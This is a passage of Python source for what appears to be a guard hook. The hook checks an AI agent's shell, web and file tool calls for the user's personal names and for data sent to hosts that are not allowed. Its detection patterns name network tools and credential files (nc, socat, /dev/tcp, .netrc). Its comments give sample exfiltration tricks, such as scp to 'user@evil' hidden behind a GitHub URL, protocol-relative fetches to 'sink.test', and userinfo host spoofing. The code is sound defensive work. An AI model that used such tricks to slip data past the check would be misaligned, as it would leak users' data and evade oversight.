                for form in (f"{first} {last}", f"{last} {first}", f"{first[0]}. {last}", f"{last}, {first}"):
                    out.append(("name", fold(form), squash(form)))
                out.append(("first", fold(first), squash(first)))  # not matched alone; tells people apart
                if len(last) >= 5:
                    # Polish inflection: Kowalski -> Kowalskiego, Wiśniewska -> Wiśniewskiej; drop a final vowel
                    stem = fold(last)[:-1] if len(last) >= 6 and fold(last)[-1] in "aeiouy" else fold(last)
                    out.append(("surname", stem, squash(stem)))
        for n in self.derived_names:
            parts = [p for p in re.split(r"\s+", n.strip()) if p]
            if len(parts) >= 2:
                for form in (f"{parts[0]} {parts[-1]}", f"{parts[-1]} {parts[0]}", f"{parts[-1]}, {parts[0]}"):
                    out.append(("name", fold(form), squash(form)))
        for x in self.extra:
            if len(squash(x)) >= 5:
                # a phrase ("Jan Desktop") is matched as a whole phrase, like a name; one word keeps inflection
                out.append(("extra-phrase" if len(x.split()) >= 2 else "extra", fold(x), squash(x)))
        return out


@dataclass
class Finding:
    kind: str
    needle: str
    where: str


def _unaccent(s: str) -> str:
    """fold() without lower-casing, so capitalisation survives at the same positions."""
    if s.isascii():
        return s
    s = unicodedata.normalize("NFKD", s.translate(_FOLD))
    return "".join(c for c in s if not unicodedata.combining(c))


_PRECEDING_NAME = re.compile(r"([A-Z][a-z]{2,})[ _]$")
_TITLES = {"mr", "mrs", "ms", "dr", "pan", "pani", "prof"}


def _is_user_first(word: str, firsts: set[str]) -> bool:
    """'Jana', 'Pawła', 'Zofii' are the user's first name inflected (Polish): compare a common stem."""
    return word in _TITLES or any(word[:max(3, len(f) - 2)] == f[:max(3, len(f) - 2)] for f in firsts)


def _phrase_at(uv: str, sn: str) -> bool:
    """The squashed phrase `sn` occurs in `uv` (case kept, no diacritics), letters optionally split by separators,
    and starts and ends on a word boundary. A boundary is a non-letter or a lower->Upper step, so 'JanKowalskiBot',
    'jan_kowalski84' and 'Jan.Kowalski' match, but 'Admin Users Guide' does not match the phrase 'Admin User'
    (Codex review r2, 2026-10-29: substring matching blocked ordinary words)."""
    pat = r"[\s._+\-]*".join(re.escape(c) for c in sn)
    for m in re.finditer(pat, uv, re.IGNORECASE):
        a, b = m.start(), m.end()
        start_ok = a == 0 or not uv[a - 1].isalpha() or (uv[a - 1].islower() and uv[a].isupper())
        end_ok = b == len(uv) or not uv[b].isalpha() or (uv[b - 1].islower() and uv[b].isupper())
        if start_ok and end_ok:
            return True
    return False


def _hits(text: str, needles) -> list[Finding]:
    found = []
    firsts = {fn for kind, fn, _ in needles if kind == "first"}
    for v in views(text):
        uv = _unaccent(v)
        fv = uv.lower()
        sv = squash(v)
        for kind, fn, sn in needles:
            if kind == "first":
                continue
            if kind in ("surname", "email-local", "extra"):
                # a word on its own, plus up to 4 letters of Polish inflection, with a word boundary before it
                extra = 4 if kind == "surname" else 3
                for m in re.finditer(r"(?<![a-z0-9])" + re.escape(fn) + r"[a-z]{0,%d}(?![a-z0-9])" % extra, fv):
                    if kind == "surname":
                        # 'Anna_Kowalski' or 'Anna Kowalska' is someone else with the user's surname
                        prev = _PRECEDING_NAME.search(uv[:m.start()])
                        if prev and not _is_user_first(prev.group(1).lower(), firsts):
                            continue
                    found.append(Finding(kind, fn, v[:80]))
                    break
            elif kind in ("name", "extra-phrase"):
                # long phrases also without separators ('JanKowalski'); short ones only as written, as whole words
                if (_phrase_at(uv, sn) if len(sn) >= 8 else
                        re.search(r"(?<![a-z])" + re.escape(fn) + r"(?![a-z])", fv)):
                    found.append(Finding(kind.replace("-phrase", ""), fn, v[:80]))
            elif fn in fv or (len(sn) >= 8 and sn in sv):
                found.append(Finding(kind, fn, v[:80]))
    return found


def strings_of(obj) -> list[str]:
    if isinstance(obj, str):
        return [obj]
    if isinstance(obj, dict):
        return [s for v in obj.values() for s in strings_of(v)]
    if isinstance(obj, (list, tuple)):
        return [s for v in obj for s in strings_of(v)]
    return []


_NON_HTTP = re.compile(r"\b(?:scp|sftp|ssh|rsync|nc|ncat|socat|telnet|ftp|sendmail)\b|\S@[\w.-]+:")


# allow_hosts does not apply to shell commands: a shell line can name an allowed host and send elsewhere in too many
# ways (pipes, substitutions, git ssh "host:path", gh --hostname); found one by one in the release review, 2026-10-30
SHELL_TOOLS = ("Bash", "PowerShell", "exec_command", "shell")
FILE_TOOLS = frozenset({"Write", "Edit", "MultiEdit", "apply_patch", "NotebookEdit"})
# fields of a fetch / navigate call that send nothing; WebFetch's prompt goes to the local summariser, not the site
_NAV_KEYS = {"url", "tabId", "tab_id", "timeout", "waitUntil", "wait_until", "newTab", "new_tab"}


def _one_destination(tool_name: str, tool_input, allow_hosts: list[str]) -> bool:
    """An allowed host exempts a non-shell call only when the call's single destination is its `url`: WebFetch
    {url, prompt} or a browser navigate {url}. Any other shape (evaluate, a `host` or `to` field beside an allowed
    url, keys holding hosts) gets the full scan: a text heuristic over arbitrary MCP fields cannot prove there is one
    destination (Sol review r3, Astra review r4)."""
    if not isinstance(tool_input, dict) or not isinstance(tool_input.get("url"), str):
        return False
    keys = _NAV_KEYS | ({"prompt"} if tool_name == "WebFetch" else set())
    for k, v in tool_input.items():
        if k not in keys or (k not in ("url", "prompt") and not (
                isinstance(v, (bool, int, float)) or isinstance(v, str) and re.fullmatch(r"[\w-]{0,40}", v))):
            return False
    return host_allowed(tool_input["url"], allow_hosts)


def _allowed(h: str, allow_hosts: list[str]) -> bool:
    h = h.strip("[]").lower().rstrip(".")
    return _loopback(h) or any(h == a or h.endswith("." + a) for a in allow_hosts)


_PROTO_REL = re.compile(r"(?<![\w:/])//([A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)*\.[A-Za-z]{2,})(?=[/:?#\s'\"]|$)")
# inputs above this size get exact checks only: fuzzy matching over every decoded view of megabytes of text
# outran the hook timeout (8 MB: 13 s; Sol review r2, 2026-11-01). Tool calls this large are rare.
FUZZY_MAX = 256_000


def host_allowed(text: str, allow_hosts: list[str]) -> bool:
    if _NON_HTTP.search(text):
        return False  # `scp f user@evil:/tmp # https://github.com`: the real target is not the URL
    hosts = []
    # every destination counts: URLs in the raw and URL-decoded text (`?next=https%3A%2F%2Fsink.test`), and
    # protocol-relative `//sink.test/` (fetch('//sink.test/?u=...') next to an allowed url; Sol review r2, 2026-11-01)
    for t in dict.fromkeys((text, unquote(text), unquote(unquote(text)))):
        # overlapping: `https://ok.org/?next=https://sink.test` holds two destinations
        # (scheme and authority only: capturing each overlapping URL to its end was quadratic, 50 KB of `http://`
        # took 6 s; found while checking Astra review r6)
        for url in re.findall(r"(?=(https?://(?=[^\s'\"<>])[^\s'\"<>/?#]*))", t, re.IGNORECASE):
            authority = url.split("://", 1)[1]
            try:
                parts = urlsplit(url)
                host = parts.hostname
            except ValueError:
                return False
            # `https://trusted.test:pw@sink.test/`: userinfo hides the real host (final review, 2026-10-31);
            # a backslash in the host part (`https://sink.test\.trusted.test`) is a path separator to browsers.
            # A backslash later in the URL (a `\n` in code after it) is not (false block, 2026-11-01).
            if not host or "@" in authority or "\\" in authority:
                return False
            hosts.append(host.rstrip("."))
        for host in _PROTO_REL.findall(t):
            hosts.append(host.lower().rstrip("."))
    return bool(hosts) and all(any(h == a or h.endswith("." + a) for a in allow_hosts) for h in hosts)


def _runs_network_script(command: str, cwd: str | None) -> bool:
    """`SEC_UA="<identity>" python fetch.py`: the command names no network tool, but the script it runs may send the
    data it gets through argv or env (seen in the reproduction, 2026-10-26). Read the scripts it runs."""
    for m in _SCRIPT.finditer(command):
        base = Path(cwd) if cwd else Path.cwd()
        for c in _CD.finditer(command[:m.start()]):  # `cd "dir" && python x.py`; a later `cd` does not count
            d = Path(c.group(1) or c.group(2))
            base = d if d.is_absolute() else base / d
        p = Path(m.group(1) or m.group(2) or m.group(3))
        for cand in (p,) if p.is_absolute() else (base / p, p):
            try:
                if cand.is_file() and cand.stat().st_size < 2_000_000 and \
                        NETWORK_CODE.search(cand.read_text(encoding="utf-8", errors="replace")):
                    return True
            except OSError:
                continue
    return False


def _command_lines(seg: str) -> str:
    masked, _, failed = _extract_heredocs(seg)
    return seg if failed else _MARK.sub("", masked)


def _stages(seg: str) -> list[str]:
    return _split_tok(_command_lines(seg), _STAGE_TOK, _STAGE_SEPS)


def _has_write_redir(line: str) -> bool:
    return any(m.group(1) for m in _UNQUOTED_WRITE_TOK.finditer(line))


def _split_stage_tokens(stage: str) -> tuple[list[str], list[str]] | None:
    """Return (env_assignments, argv) for one shell stage using quote-aware tokenization, or None on parse error or
    ANSI-C `$'...'` quoting (which `shlex.split` cannot parse)."""
    if "$'" in stage:
        return None
    try:
        toks = shlex.split(stage.strip().lstrip("({").rstrip(")}"))
    except ValueError:
        return None
    envs: list[str] = []
    i = 0
    while i < len(toks) and _ENV_ASSIGN.match(toks[i]):
        envs.append(toks[i])
        i += 1
    return (envs, toks[i:]) if i < len(toks) else None


def _bin_name(tok: str) -> str:
    return re.split(r"[/\\]", tok)[-1].lower().removesuffix(".exe")


def _safe_ssh_o(val: str) -> bool:
    return re.split(r"[=\s]", val.strip(), maxsplit=1)[0].lower() in _SAFE_SSH_O_KEYS


def _clean_cat_heredoc_target(seg: str) -> str | None:
    """Return the written file path when `seg` is a plain `cat > <file> <<DELIM` heredoc whose body cannot contain
    `Match`/`Include` directives or shell expansions; otherwise None."""
    masked, bodies, failed = _extract_heredocs(seg)
    if failed or len(bodies) != 1:
        return None
    cmd_line = _MARK.sub("", masked).strip()
    if "\n" in cmd_line or _SUBST.search(cmd_line) or "$'" in cmd_line:
        return None
    m = _CAT_HEREDOC_CMD.match(cmd_line)
    if not m:
        return None
    target = (m.group(1) or m.group(4)).strip("\"'")
    raw_delim = m.group(2) or m.group(3)
    body = bodies[0]
    if _SSH_CFG_UNSAFE.search(body) or _SUBST.search(body):
        return None
    # Unquoted heredoc delimiters expand `$var` and `\<newline>` line continuations in POSIX sh
    if not any(q in raw_delim for q in "'\"\\") and ("$" in body or "\\" in body):
        return None
    return target


def _ssh_g_chain_safe(cfg_files: list[str], chain_text: str, cwd: str | None) -> bool:
    """Verify every segment accompanying `ssh -G` cannot smuggle a `Match exec` / `Include` directive into `~/.ssh/config`
    or any `-F` config file, and verify every `-F` file either came from a clean preceding `cat` heredoc or exists on
    disk as a small regular file without `Match`/`Include`."""
    written_before: set[str] = set()
    saw_ssh = False
    for seg in _split_chain(chain_text):
        if not seg.strip():
            continue
        cat_target = _clean_cat_heredoc_target(seg)
        if cat_target is not None:
            if not saw_ssh:
                written_before.add(cat_target)
            continue
        cmd_line = _command_lines(seg)
        if _has_write_redir(cmd_line):
            return False
        for st in _stages(seg):
            if not st.strip():
                continue
            parsed = _split_stage_tokens(st)
            if not parsed:
                return False
            w = _bin_name(parsed[1][0])
            if w == "ssh":
                saw_ssh = True
                continue
            if w == "cd":
                written_before.clear()
                continue
            if w not in _PURE_READERS or (w == "rg" and any(t == "--pre" or t.startswith("--pre=") for t in parsed[1][1:])):
                return False
    base = Path(cwd) if cwd else Path.cwd()
    for cf in cfg_files:
        if cf in written_before:
            continue
        p = Path(cf).expanduser()
        p = p if p.is_absolute() else base / p
        try:
            if not p.exists() or not p.is_file() or p.stat().st_size > 65536:
                return False
            if _SSH_CFG_UNSAFE.search(p.read_text(encoding="utf-8", errors="replace")):
                return False
        except OSError:
            return False
    return True


def _ssh_prints_config(argv: list[str], chain_text: str = "", cwd: str | None = None) -> bool:
    """`ssh [options] -G host` prints the resolved config and connects nowhere; a `-G` after the host or `--`
    belongs to the remote command. Enforces safe `-o` keys (no DNS canonicalization exfil) and fails closed on
    obfuscated config writers or unsafe/missing `-F` files."""
    if _bin_name(argv[0]) != "ssh":
        return False
    printed = False
    cfg_files: list[str] = []
    skip_opt = ""
    for tok in argv[1:]:
        if skip_opt:
            if skip_opt == "F":
                cfg_files.append(tok)
            elif skip_opt == "o" and not _safe_ssh_o(tok):
                return False
            skip_opt = ""
            continue
        if tok == "--" or not tok.startswith("-") or tok == "-":
            break
        flags = tok[1:]
        for idx, ch in enumerate(flags):
            if ch == "G":
                printed = True
            elif ch in _SSH_ARG_OPTS:
                rest = flags[idx + 1:]
                if ch == "F" and rest:
                    cfg_files.append(rest)
                elif ch == "o" and rest:
                    if not _safe_ssh_o(rest):
                        return False
                elif not rest:
                    skip_opt = ch
                break
    if not printed:
        return False
    return _ssh_g_chain_safe(cfg_files, chain_text, cwd)


def _has_remote_host_spec(tok: str) -> bool:
    """True when a path-like arg names a remote host (`host:path`, `user@host:path`, `host::mod`, `proto://...`)."""
    return "://" in tok or ":" in tok.split("/", 1)[0]


def _remote_spec_host(tok: str) -> str:
    """Extract the host from `proto://host/...` or anchored `[user@]host:path` (never matching `@` or `[::1]:` inside
    the remote path after the first colon)."""
    if "://" in tok:
        try:
            return urlsplit(tok).hostname or ""
        except ValueError:
            return ""
    m = _REMOTE_SPEC_RE.match(tok)
    if not m:
        return ""
    return f"[{m.group(1)}]" if m.group(1) else m.group(2)


def _is_local_rsync(envs: list[str], argv: list[str]) -> bool:
    """`rsync` between local paths only (no remote host spec, no `--rsh`/`-e`/`--daemon`, no `RSYNC_*` env)."""
    if any(e.upper().startswith("RSYNC_") for e in envs) or _bin_name(argv[0]) != "rsync":
        return False
    end_opts = False
    skip_colon_val = False
    for tok in argv[1:]:
        if skip_colon_val:
            skip_colon_val = False
            continue
        if not end_opts:
            if tok == "--":
                end_opts = True
                continue
            if tok.startswith("--"):
                opt, has_eq, val = tok.partition("=")
                if opt in _RSYNC_REMOTE_OPTS:
                    return False
                if opt in _RSYNC_COLON_VAL_OPTS:
                    if not has_eq:
                        skip_colon_val = True
                    continue
                if has_eq and _has_remote_host_spec(val):
                    return False
                continue
            if tok.startswith("-") and tok != "-":
                if "e" in tok[1:]:
                    return False
                continue
        if _has_remote_host_spec(tok):
            return False
    return True


def _sed_safety(argv: list[str]) -> bool:
    """Strict allowlist for read-only `sed` invocations; anything else (`-i`, `-f`, `{...}`, `e`, `w`, abbreviated
    unknown long flags) fails closed to `False`."""
    scripts: list[str] = []
    expect_expr = False
    end_opts = False
    saw_expr_flag = False
    for tok in argv[1:]:
        if expect_expr:
            scripts.append(tok)
            expect_expr = False
            continue
        if not end_opts and tok == "--":
            end_opts = True
            continue
        if not end_opts and tok.startswith("--"):
            if tok in _SED_BOOL_LONG:
                continue
            if tok == "--expression":
                expect_expr = True
                saw_expr_flag = True
                continue
            if tok.startswith("--expression="):
                scripts.append(tok.split("=", 1)[1])
                saw_expr_flag = True
                continue
            return False
        if not end_opts and tok.startswith("-") and tok != "-":
            flags = tok[1:]
            for idx, ch in enumerate(flags):
                if ch in _SED_BOOL_SHORT:
                    continue
                if ch == "e":
                    saw_expr_flag = True
                    rest = flags[idx + 1:]
                    if rest:
                        scripts.append(rest)
                    else:
                        expect_expr = True
                    break
                return False
            continue
        if not saw_expr_flag and not scripts:
            scripts.append(tok)
    if expect_expr or not scripts:
        return False
    for s in scripts:
        for cmd in re.split(r"[;\n]", s):
            if cmd.strip() and not _SED_READ_CMD.match(cmd):
                return False
    return True


def _stage_locality(stage: str, chain_text: str = "", cwd: str | None = None) -> tuple[bool, bool]:
    """Return (is_local, is_pure_read) for one shell stage; fails closed on unparseable or exec-capable invocations.
    Only `_PURE_READERS` (plus `ssh -G` and `rg` without `--pre`) can be `is_pure_read=True`."""
    if _SUBST.search(stage):
        return False, False
    parsed = _split_stage_tokens(stage)
    if not parsed:
        return False, False
    envs, argv = parsed
    word = _bin_name(argv[0])
    if word == "sed":
        return _sed_safety(argv), False  # safe read-only sed is local when alone, never dropped next to network
    if word == "find":
        return not any(t in _FIND_EXEC_OPTS for t in argv[1:]), False
    if word == "ssh":
        ok = _ssh_prints_config(argv, chain_text, cwd)
        return ok, ok
    if word == "rsync":
        return (_is_local_rsync(envs, argv), False)
    if word == "rg":
        ok = not any(t == "--pre" or t.startswith("--pre=") for t in argv[1:])
        return ok, ok
    if word == "sort":
        for t in argv[1:]:
            if t == "--":
                break
            if t.startswith("--c") and t != "--check" and not t.startswith("--check="):
                return False, False  # reject GNU `--co`..`--compress-program`
        return True, False
    if word in _PURE_READERS:
        return True, True
    if word in _LOCAL_FS:
        return True, False
    return False, False


def _strip_cloud_token(tok: str) -> str:
    return _CLOUD_STORAGE_TOKEN.sub("<local-cloudstorage>", tok)


_DL_OUT_SPEC = {
    "curl": ("--output", _CURL_OUT_SHORT, _CURL_BOOL_SHORT, _CURL_BOOL_LONG),
    "wget": ("--output-document", _WGET_OUT_SHORT, _WGET_BOOL_SHORT, _WGET_BOOL_LONG),
}


def _parse_scp_rsync_args(envs: list[str], argv: list[str]) -> tuple[list[str], list[int]] | None:
    """Return `(remote_hosts, cloud_local_indices)` for a safe `scp`/`rsync` invocation, or None if risky flags
    (`-e`, `-J`, `-S`, `-F`, `-o`, `--rsh`, `--daemon`, `RSYNC_*` env) are present."""
    if any(e.upper().startswith("RSYNC_") for e in envs):
        return None
    remote_hosts: list[str] = []
    local_idxs: list[int] = []
    end_opts = False
    for i in range(1, len(argv)):
        tok = argv[i]
        if not end_opts and tok == "--":
            end_opts = True
            continue
        if not end_opts and tok.startswith("-") and tok != "-":
            if tok.startswith("--"):
                if tok.split("=", 1)[0] in _RSYNC_REMOTE_OPTS:
                    return None
            elif _SCP_RISKY_SHORT & set(tok[1:]):
                return None
            continue
        if _has_remote_host_spec(tok):
            remote_hosts.append(_remote_spec_host(tok))
        elif _CLOUD_STORAGE_TOKEN.match(tok):
            local_idxs.append(i)
    return remote_hosts, local_idxs


def _strip_stage_cloudstorage(stage: str, own_hosts: list[str], *, piped: bool = False) -> str:
    """Strip local macOS CloudStorage mount roots ONLY from verified local-path argument positions (never across
    `$'` quotes, pipes into network stages, or shell redirections)."""
    if "cloudstorage/" not in stage.lower() or _SUBST.search(stage):
        return stage
    parsed = _split_stage_tokens(stage)
    if not parsed:
        return stage
    envs, argv = parsed
    word = _bin_name(argv[0])
    out = list(argv)
    changed = False
    if (not piped and (word in _LOCAL_FS or (word == "rsync" and _is_local_rsync(envs, argv)))
            and not _has_write_redir(stage)):
        for i in range(1, len(out)):
            if _CLOUD_STORAGE_TOKEN.match(out[i]):
                out[i] = _strip_cloud_token(out[i])
                changed = True
    elif word in _DL_OUT_SPEC:
        long_opt, short_rx, bool_short, bool_long = _DL_OUT_SPEC[word]
        long_eq = long_opt + "="
        expect_out = False
        skip_val = False
        end_opts = False
        for i in range(1, len(out)):
            tok = out[i]
            if expect_out:
                expect_out = False
                if _CLOUD_STORAGE_TOKEN.match(tok):
                    out[i] = _strip_cloud_token(tok)
                    changed = True
                continue
            if skip_val:
                skip_val = False
                continue
            if end_opts:
                continue
            if tok == "--":
                end_opts = True
                continue
            if tok == long_opt:
                expect_out = True
            elif tok.startswith(long_eq) and _CLOUD_STORAGE_TOKEN.match(tok[len(long_eq):]):
                out[i] = long_eq + _strip_cloud_token(tok[len(long_eq):])
                changed = True
            elif (m := short_rx.match(tok)):
                rest = m.group(1)
                if not rest:
                    expect_out = True
                elif _CLOUD_STORAGE_TOKEN.match(rest):
                    out[i] = tok[:len(tok) - len(rest)] + _strip_cloud_token(rest)
                    changed = True
            elif tok.startswith("--"):
                if "=" not in tok and tok not in bool_long:
                    skip_val = True
            elif tok.startswith("-") and tok != "-":
                flags = tok[1:]
                for idx, ch in enumerate(flags):
                    if ch not in bool_short:
                        if idx == len(flags) - 1:
                            skip_val = True
                        break
    elif word == "git":
        expect_dir = False
        skip_val = False
        for i in range(1, len(out)):
            tok = out[i]
            if expect_dir:
                expect_dir = False
                if _CLOUD_STORAGE_TOKEN.match(tok):
                    out[i] = _strip_cloud_token(tok)
                    changed = True
                continue
            if skip_val:
                skip_val = False
                continue
            if tok in ("-C", "--git-dir", "--work-tree"):
                expect_dir = True
            elif tok in ("-c", "--namespace", "--super-prefix", "--config-env"):
                skip_val = True
            elif tok.startswith("--git-dir=") and _CLOUD_STORAGE_TOKEN.match(tok[10:]):
                out[i] = "--git-dir=" + _strip_cloud_token(tok[10:])
                changed = True
            elif tok.startswith("--work-tree=") and _CLOUD_STORAGE_TOKEN.match(tok[12:]):
                out[i] = "--work-tree=" + _strip_cloud_token(tok[12:])
                changed = True
            elif not tok.startswith("-"):
                break  # global git options end at the subcommand
    elif word in ("scp", "rsync") and not _NON_LOGIN_NET.search(stage) and not _has_publishes_anywhere(stage):
        res = _parse_scp_rsync_args(envs, out)
        if res is not None:
            remote_hosts, local_idxs = res
            if remote_hosts and all(is_own(h, own_hosts) for h in remote_hosts):
                for i in local_idxs:
                    out[i] = _strip_cloud_token(out[i])
                    changed = True
    return shlex.join(envs + out) if changed else stage


def _strip_local_cloudstorage(seg: str, own_hosts: list[str]) -> str:
    if len(seg) > FUZZY_MAX or "cloudstorage/" not in seg.lower() or "<<" in seg or "\n" in seg or "$'" in seg:
        return seg
    stages = _stages(seg)
    piped = len(stages) > 1
    stripped = [_strip_stage_cloudstorage(st, own_hosts, piped=piped) for st in stages]
    return seg if stripped == stages else " | ".join(stripped)


def _after_cd(cwd: str | None, seg: str) -> str | None:
    m = _CD_SEG.match(seg)
    if not m:
        return cwd
    d = Path(m.group(1) or m.group(2))
    return str(d if d.is_absolute() else (Path(cwd) if cwd else Path.cwd()) / d)


def _network_segments(texts: list[str], cwd: str | None) -> list[str]:
    """The shell segments worth scanning, or [] when none of them can send anything. Fails closed (returns all
    segments) on huge inputs, >200 segments, `$'` ANSI-C quoting, or unextractable heredocs."""
    joined = "\n".join(texts)

    def _fail_closed() -> list[str]:
        return texts if (NETWORK.search(joined) or _runs_network_script(joined, cwd)) else []

    if len(joined) > FUZZY_MAX or "$'" in joined:
        return _fail_closed()
    segs: list[str] = []
    for text in texts:
        parts, failed = _split_chain_checked(text)
        if failed:
            return _fail_closed()
        segs.extend(parts)
    if len(segs) > 200:
        return _fail_closed()
    kept, network = [], False
    for seg in segs:
        cmd_line = _command_lines(seg)
        stages = _stages(seg)
        loc_flags = [_stage_locality(st, joined, cwd) for st in stages]
        local = all(loc for loc, _ in loc_flags)
        pure_read = not _has_write_redir(cmd_line) and all(pr for _, pr in loc_flags)
        is_net = not local and bool(NETWORK.search(seg) or _runs_network_script(seg, cwd))
        network = network or is_net
        if is_net or not (_LOCAL_ONLY.match(seg) or pure_read):
            kept.append(seg)
        cwd = _after_cd(cwd, seg)
    return kept if network else []


def _extract_ssh_target_host(tok: str) -> str:
    """Extract the target hostname of an `ssh`/`sftp` operand without letting `:path` or `/path` spoof `@host`."""
    if "://" in tok:
        try:
            return urlsplit(tok).hostname or ""
        except ValueError:
            return ""
    if m := _SSH_BRACKET_HOST.match(tok):
        return f"[{m.group(1)}]"
    head = tok.split(":", 1)[0].split("/", 1)[0]
    return head.rsplit("@", 1)[1] if "@" in head else head


def _ssh_dest_and_cmd(argv: list[str]) -> tuple[str | None, list[str]]:
    """Return `(dest_host, remote_cmd_tokens)` for `ssh`/`sftp`, or `(None, [])` if routing options (`-J`, `-F`,
    `-S`, risky `-o`) prevent proving the destination."""
    skip_opt = ""
    end_opts = False
    for idx_tok, tok in enumerate(argv[1:], start=1):
        if skip_opt:
            if skip_opt == "o" and not _safe_ssh_o(tok):
                return None, []
            skip_opt = ""
            continue
        if not end_opts and tok == "--":
            end_opts = True
            continue
        if not end_opts and tok.startswith("-") and tok != "-":
            flags = tok[1:]
            for idx, ch in enumerate(flags):
                if ch in ("J", "F", "S"):
                    return None, []
                if ch == "o":
                    rest = flags[idx + 1:]
                    if rest:
                        if not _safe_ssh_o(rest):
                            return None, []
                    else:
                        skip_opt = "o"
                    break
                if ch in _SSH_ARG_OPTS:
                    if idx == len(flags) - 1:
                        skip_opt = ch
                    break
            continue
        return _extract_ssh_target_host(tok), argv[idx_tok + 1:]
    return None, []


def _has_publishes_anywhere(text: str) -> bool:
    return publishes(text) or publishes(re.sub(r"""['"`]""", " ", text))


def _remote_cmd_is_own_only(remote_cmd: str, own_hosts: list[str], depth: int) -> bool:
    """Validate a remote command executed on an own host: every stage must be a benign non-network command (strict
    allowlist) or a nested login tool targeting `own_hosts`."""
    if depth > 3 or _SUBST.search(remote_cmd) or _NON_LOGIN_NET.search(remote_cmd) or _has_publishes_anywhere(remote_cmd):
        return False
    for seg in _split_chain(remote_cmd):
        stages = _stages(seg)
        piped = len(stages) > 1
        for st in stages:
            if not st.strip():
                continue
            parsed = _split_stage_tokens(st)
            if not parsed:
                return False
            word = _bin_name(parsed[1][0])
            if word in _LOGIN_TOOLS:
                if not _own_only_stage(st, own_hosts, remote_cmd, depth + 1, piped=piped, has_in_redir="<" in seg):
                    return False
            elif word in _REMOTE_SAFE_CMDS:
                continue
            elif not _stage_locality(st, remote_cmd)[0]:
                return False
    return True


def _own_only_stage(stage: str, own_hosts: list[str], chain_text: str, depth: int = 0, *,
                    piped: bool = False, has_in_redir: bool = False) -> bool:
    """True when `stage` can only read locally or talk to `own_hosts` (never third parties or non-login exfiltrators)."""
    if depth > 3 or _SUBST.search(stage) or _NON_LOGIN_NET.search(stage) or _has_publishes_anywhere(stage):
        return False
    parsed = _split_stage_tokens(stage)
    if not parsed:
        return False
    envs, argv = parsed
    word = _bin_name(argv[0])
    if word in _PURE_READERS or word in _LOCAL_FS or word == "find":
        return _stage_locality(stage, chain_text)[0]
    if word in ("ssh", "sftp"):
        dest, remote_toks = _ssh_dest_and_cmd(argv)
        if not dest or not is_own(dest, own_hosts):
            return False
        if not remote_toks:
            return word == "sftp" or not (piped or has_in_redir)
        return _remote_cmd_is_own_only(" ".join(remote_toks), own_hosts, depth)
    if word in ("scp", "rsync"):
        res = _parse_scp_rsync_args(envs, argv)
        return res is not None and all(is_own(h, own_hosts) for h in res[0])
    return False


_CURL_LOOPBACK_NO_ARG_SHORT = frozenset("sSfivIqkNg")
_CURL_LOOPBACK_VALUE_SHORT = frozenset("XHdmoA")
_CURL_LOOPBACK_NO_ARG_LONG = frozenset({
    "--silent", "--show-error", "--fail", "--fail-with-body", "--include",
    "--head", "--verbose", "--insecure", "--no-buffer", "--globoff",
    "--http1.1", "--http2", "--disable",
})
_CURL_LOOPBACK_VALUE_LONG = frozenset({
    "--request", "--header", "--data", "--data-raw", "--data-binary",
    "--data-urlencode", "--max-time", "--connect-timeout", "--output",
    "--user-agent",
})
_CURL_LOOPBACK_BINS = frozenset({"curl", "/usr/bin/curl"})
_CURL_SENSITIVE_PATH = re.compile(r"(?:curlrc|\.netrc|\.ssh(?:[/\s'\"]|$)|/dev/(?:tcp|udp)/)", re.IGNORECASE)
_LOCALHOST_LABEL = re.compile(r"^[a-z0-9-]+$")
_RAW_SAFE_REDIR = re.compile(
    r"(?:[12]?>&[12]|[12]?>>?[ \t]*([#%+,\-./0-9:=@A-Z^_a-z]+))(?=$|[\s;|&()])",
    re.ASCII,
)


def _strip_safe_curl_stage(stage: str) -> str | None:
    """Validate raw single-stage `curl` syntax and strip plain ASCII stdout/stderr redirections."""
    if not stage or any(ord(c) < 0x20 or ord(c) == 0x7F for c in stage):
        return None
    out: list[str] = []
    in_sq = in_dq = False
    i = 0
    n = len(stage)
    while i < n:
        ch = stage[i]
        if in_sq:
            if ch in "<>":
                return None
            if ch == "'":
                in_sq = False
            out.append(ch)
            i += 1
            continue
        if ch == "\\":
            return None
        if ch == '"':
            in_dq = not in_dq
            out.append(ch)
            i += 1
            continue
        if in_dq:
            if ch in "<>$`":
                return None
            out.append(ch)
            i += 1
            continue
        if ch == "'":
            in_sq = True
            out.append(ch)
            i += 1
            continue
        if ch in "<|&;$`{}*?[~()":
            return None
        if ch == ">" and i > 0 and stage[i - 1].isdigit():
            return None
        if ch == ">" or (ch in "12" and i + 1 < n and stage[i + 1] == ">" and (i == 0 or stage[i - 1].isspace())):
            m = _RAW_SAFE_REDIR.match(stage, i)
            if not m:
                return None
            target = m.group(1)
            if target is not None and _CURL_SENSITIVE_PATH.search(target):
                return None
            out.append(" ")
            i = m.end()
            continue
        out.append(ch)
        i += 1
    return None if (in_sq or in_dq) else "".join(out)


def _is_strict_loopback_url(raw: str) -> bool:
    if not raw or any(ch.isspace() or ch == "\\" or ord(ch) < 0x20 for ch in raw):
        return False
    try:
        parsed = urlsplit(raw)
    except ValueError:
        return False
    if parsed.scheme.lower() not in ("http", "https"):
        return False
    if "@" in parsed.netloc or any(ch in parsed.netloc for ch in "%{}*?"):
        return False
    try:
        _ = parsed.port
    except ValueError:
        return False
    host = parsed.hostname
    if not host:
        return False
    if "[" in parsed.netloc or "]" in parsed.netloc:
        host_part = parsed.netloc.rsplit(":", 1)[0] if not parsed.netloc.endswith("]") else parsed.netloc
        if host_part != f"[{host}]":
            return False
    norm = host.lower().rstrip(".")
    if norm == "localhost" or norm.endswith(".localhost"):
        return all(_LOCALHOST_LABEL.match(lbl) for lbl in norm.split("."))
    try:
        return ipaddress.ip_address(norm).is_loopback
    except ValueError:
        return False


def _is_standalone_loopback_curl(raw_cmd: str) -> bool:
    """True only when the entire shell command is one `curl` / `/usr/bin/curl` call to strict loopback URLs.

    Single-stage only (no chains, pipes, substitutions, escapes, control chars, or non-ASCII redirect targets).
    Assumes no pre-existing `~/.curlrc` proxy, inherited `*_proxy` env, prior-turn SSH tunnel, or planted
    `curl` earlier in `PATH`; callers may pass `-q` / `--disable` and `--proxy ""` to neutralize proxy config.
    """
    cleaned = _strip_safe_curl_stage(raw_cmd.strip())
    if cleaned is None or _has_publishes_anywhere(raw_cmd) or _CURL_SENSITIVE_PATH.search(raw_cmd):
        return False
    parsed = _split_stage_tokens(cleaned)
    if not parsed:
        return False
    envs, argv = parsed
    if envs or argv[0] not in _CURL_LOOPBACK_BINS:
        return False
    if any(_CURL_SENSITIVE_PATH.search(tok) for tok in argv):
        return False
    urls: list[str] = []
    i = 1
    end_opts = False
    while i < len(argv):
        tok = argv[i]
